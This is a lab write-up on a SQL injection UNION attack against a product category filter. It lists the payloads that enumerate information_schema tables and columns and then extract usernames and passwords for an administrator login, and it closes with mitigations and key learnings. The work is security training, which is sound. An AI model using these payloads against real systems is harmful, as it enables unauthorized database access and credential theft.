# SQL Injection - Listing Database Contents on Non-Oracle Databases

## Vulnerability Name

SQL injection UNION attack to list non-Oracle database contents.

## Description

The product category filter allowed SQL injection through the `category` parameter. By querying `information_schema`, it was possible to discover the users table, identify the username/password columns, extract the administrator password, and log in as the administrator user.

## Exploitation Steps

1. Captured the category filter request in Burp Proxy and sent it to Repeater.
2. Confirmed the column count and text-rendering column with `UNION SELECT` probes.
3. Queried `information_schema.tables` to identify the users table.
4. Queried `information_schema.columns` and then extracted usernames and passwords.
5. Logged in as `administrator` and confirmed the lab banner changed to `Solved`.

## Payloads Used

List database tables:

```text
' UNION SELECT table_name, NULL FROM information_schema.tables--
```

List columns for the discovered users table:

```text
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_yoqgdq'--
```

Extract credentials:

```text
' UNION SELECT username_dlhmae, password_xkwwxs FROM users_yoqgdq--
```

Observed lab-specific identifiers:

```text
Table: users_yoqgdq
Username column: username_dlhmae
Password column: password_xkwwxs
```

## Mitigation Techniques

1. Use prepared statements with bound parameters.
2. Do not expose database errors or metadata through application responses.
3. Restrict the database account so it cannot read unnecessary system metadata.
4. Store passwords using strong salted hashes, never reversible plaintext.
5. Add logging and alerting for suspicious `UNION`, `information_schema`, and metadata access patterns.

## Key Learnings

When table and column names are randomized, database metadata tables become the main path to exploitation. The exploit flow is: determine structure, find the sensitive table, identify useful columns, then extract credentials and verify impact through login.
